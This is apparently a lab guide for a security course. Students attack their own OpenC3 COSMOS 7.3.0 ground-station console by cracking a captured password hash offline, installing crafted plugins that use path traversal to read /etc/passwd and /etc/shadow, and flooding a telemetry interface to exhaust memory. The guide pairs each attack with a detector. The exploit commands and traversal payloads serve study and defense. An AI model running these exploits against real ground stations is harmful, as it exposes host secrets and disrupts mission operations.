# Ground-station track: COSMOS

The satellite is not the only thing an attacker reaches. The console that drives
it is software too, and its flaws never cross the radio link, so the Space IDS
cannot see them. This track is the second detection surface: what the ground
software loads, and what it is handed.

It covers three published findings in OpenC3 COSMOS (versions before 7.4.0) and
the credential step that reaches two of them.

| Finding | Surface | Detector rule | Class |
|---|---|---|---|
| CVE-2026-147525 | config / host | `config-read-traversal` | CWE-22 path traversal |
| CVE-2026-147526 | config / host | `secret-file-traversal` | CWE-22 path traversal |
| CVE-2026-147510 | telemetry / wire | `oversized-declared-length` | CWE-789 unbounded allocation |

The detector lives in `bench/cosmos-guard`. Its own README has the API; this file
is the exercise.

## Where the target comes from

The COSMOS instance you attack is **your own**, run on your machine, the same way
the satellite lab is yours. The console authenticates with a single password
(OpenC3 Core; the user model is an Enterprise feature). The class provides the
target definition and the vulnerable version to run; this repository ships the
attacker tooling, the detector, and the challenge files, not a COSMOS install.

## Step 0: install and start COSMOS 7.3.0

The target is OpenC3 COSMOS, and you run your own copy. You install it from
OpenC3; this repository ships none of COSMOS. It runs in the same virtual machine
as the satellite lab, in its own containers on its own ports, so the two do not
collide.

**The version matters.** Install **7.3.0**, the last release that still carries
the three findings. Version 7.4.0 patched all three, so on `latest` the exploits
in steps 2 and 3 do nothing. You pin the version in one line of `.env` below.

**1. Get COSMOS from OpenC3.**

```bash
git clone https://github.com/OpenC3/cosmos.git
cd cosmos
```

**2. Pin the vulnerable version and set the lab password.** Open `.env` and set
these two values, leaving the rest as they are:

```
OPENC3_TAG=7.3.0
OPENC3_SERVICE_PASSWORD=Operator!2026
```

`OPENC3_TAG=7.3.0` is what pulls the vulnerable images; `latest` would pull the
patched 7.4.0. `Operator!2026` is the password the credential lab in step 1
recovers, so setting it here ties the crack to a login that works.

**3. Bring it up.** This pulls the 7.3.0 images and starts the stack (nine
containers). The first run takes a few minutes.

```bash
OPENC3_DEVEL=0 ./openc3.sh run
```

`OPENC3_DEVEL=0` runs the released 7.3.0 images instead of building from source.
Leave this terminal running and open another one to work in.

**4. Open the console.** In the virtual machine's browser:

<http://localhost:2900>

The first visit asks you to set an admin password. COSMOS stores that one with
Argon2id, so it is not the password the wordlist recovers. The crack recovers the
**service** password, and that is the API token the attacks use. Set any admin
password and keep it.

**5. Confirm it is up and locked.**

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:2900/                      # 200
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:2900/openc3-api/plugins    # 401
```

200 then 401 means COSMOS is running and refusing anonymous calls. That is where
step 1 begins.

**Stopping and resetting.**

```bash
./openc3.sh stop                 # stop the stack, keep the data
OPENC3_DEVEL=0 ./openc3.sh run   # bring it back
./openc3.sh cleanup              # remove the stack and its volumes
```

## Step 1: get in (the credential lab)

The two path-traversal findings need an authenticated session to load a crafted
config or plugin. You do not have one. What you have is a credential hash pulled
off the mission-control host during recon and a wordlist. This step turns one into
a login.

Files, in `challenges/`:

- `cosmos_wordlist.txt`: 20,000 realistic passwords, one per line.
- `cosmos_login.hash`: the captured operator credential (salted SHA-256).
- `make_cosmos_wordlist.py`: regenerates both, reproducibly.

Run the offline crack:

```bash
python3 attacks/cosmos/crack_login.py
```

It recovers the password at wordlist line 15700 in well under a second, and prints
it. Log in to your COSMOS console with it and move to step 2.

**What the recovered password actually unlocks.** Set your COSMOS
`OPENC3_SERVICE_PASSWORD` to the value the crack recovers (`Operator!2026` in the
shipped hash). COSMOS accepts the service password verbatim as an admin API
token: `AuthModel.verify` returns true for it, so every call in steps 2 and 3
sends it as the `Authorization` header. One caveat: COSMOS's own admin-UI
password is hashed with Argon2id, which a wordlist does not crack. The SHA-256
hash here is the recovery exercise, the service password is the real token, and
the Argon2 point is the defense lesson, not a flaw in the lab.

**Why it is this fast, and what that teaches:** the hash is salted but a fast
SHA-256, so twenty thousand candidates fall instantly. A slow KDF (argon2, bcrypt)
and a password outside any wordlist would each end this attack on their own. The
weak hash and the weak password compound.

**This step is silent by design.** An offline crack sends nothing to the console,
so nothing on the console can see it. Here the defense is the password and the hash, since there is nothing to
detect. The *online* variant (walking the wordlist against the live
login) is loud, and `cosmos-guard` catches it as `credential-brute-force` on the
run of failed logins. The quiet path is the one you cannot detect; that is the
finding, not a gap.

## Step 2: escape the plugin directory (147525, 147526)

Once authenticated, a crafted config or plugin names a file by a path that leaves
the plugin tree. `ConfigParser#read_file` and the `SECRET FILE` directive both
open it without checking containment.

`cosmos-guard` models the exact decision the vulnerable versions make without a
guard, and adds the check they are missing. Prove it with the exploit suite:

```bash
cd bench/cosmos-guard
python3 -m pytest -q
```

Each finding has an exploit that fires and a benign twin that stays silent:

- `config-read-traversal`: an `INCLUDE "../../../../etc/passwd"` fires; a benign
  `INCLUDE` or `LOAD` inside the tree does not.
- `secret-file-traversal`: `SECRET FILE auth_key "../../etc/shadow"` fires; a
  secret pointing inside the plugin does not.

**Defense:** resolve every config-named path and require it to stay inside the
plugin root before opening it (`is_within` in `cosmos_guard/model.py`).

## Step 3: the telemetry DoS (147510), last

This one needs no login: it rides the telemetry interface. A LENGTH field declares
a packet far larger than any real one, and a reader that trusts it tries to
allocate gigabytes.

```bash
# included in the same suite:
python3 -m pytest -q
```

The `oversized-declared-length` rule flags the impossible length **before** any
allocation. The suite proves this with `tracemalloc`: catching a declared 4.29 GB
packet costs kilobytes, so the check does not itself become the denial of service.

It is last because it is a denial of service: run it and the interface it targets
stops answering, which ends the session you were working in.

## Doing it for real, against live COSMOS

The pytest suite proves the detector against a faithful model of the vulnerable
code. To run the exploits against a live COSMOS 7.3.0 you installed from OpenC3,
use the plugins and scripts this repo ships. Build the plugins once (uses the
COSMOS image you already pulled):

```bash
cd cosmos/target && ./build.sh      # builds a .gem per pwnsat-* plugin (MIT)
```

**147525, the TEMPLATE_FILE read.** `pwnsat-template-leak` declares
`TEMPLATE_FILE /etc/passwd`. Install it with the token and read the file back out
of the command template:

```bash
python3 attacks/cosmos/install_plugin.py \
    cosmos/target/pwnsat-template-leak/pwnsat-template-leak-1.0.0.gem \
    --password Operator!2026 --exfil PWNLEAK LEAK
# -> exfiltrated N bytes of a host file: root:x:0:0:root:/root:/bin/sh
```

**147526, the SECRET FILE read.** `pwnsat-secret-leak` declares
`SECRET FILE LEAK /etc/passwd`. Installing it starts the interface, which can only
start if `Secrets#setup` read the file. The exfil is less direct than 147525: the
bytes become a secret the interface holds, not a value you fetch back by API.

```bash
python3 attacks/cosmos/install_plugin.py \
    cosmos/target/pwnsat-secret-leak/pwnsat-secret-leak-1.0.0.gem --password Operator!2026
```

**147510, the LENGTH DoS.** `pwnsat-dos-interface` opens a LENGTH interface with
no max_length. Flood it and watch the interface memory climb (measured 70 MB to
2.2 GB before the socket closed):

```bash
python3 attacks/cosmos/install_plugin.py \
    cosmos/target/pwnsat-dos-interface/pwnsat-dos-interface-1.0.0.gem --password Operator!2026
python3 attacks/cosmos/length_dos.py --host localhost --port 38880 --seconds 20
```

**Detection, the runtime harness.** `cosmos_guard/observer.py` is the same rules
standing against real inputs. It scans a plugin directory for the two traversal
directives, judges a LENGTH header, and reads login outcomes from a COSMOS log:

```bash
cd bench/cosmos-guard
python3 -m cosmos_guard.observer scan ../../cosmos/target/pwnsat-template-leak  # 147525
python3 -m cosmos_guard.observer scan ../../cosmos/target/pwnsat-secret-leak    # 147526
python3 -m cosmos_guard.observer header ffffffff                                # 147510
```

`pwnsat-benign` is the clean baseline the scan must stay silent on. The full
evidence record, with the live numbers, is in `cosmos/VERIFICATION.md`.

## Remoteness, stated plainly

- **CVE-2026-147510 is remote** (the telemetry interface).
- **CVE-2026-147525 and CVE-2026-147526 are reached through loading a crafted
  config or plugin**, which is the authenticated console surface, not an
  unauthenticated packet. Do not describe all three as remote.

## Confirm before quoting numbers

`model.py` is a faithful model of the vulnerable code paths, not a copy of OpenC3.
Before any course text quotes specifics, confirm against the advisories: the exact
directives that funnel into `ConfigParser#read_file` (the detector is
keyword-agnostic; `READ_FILE_KEYWORDS` is the seed), the LENGTH field layout for
the mission's interface, and each CVSS base score.
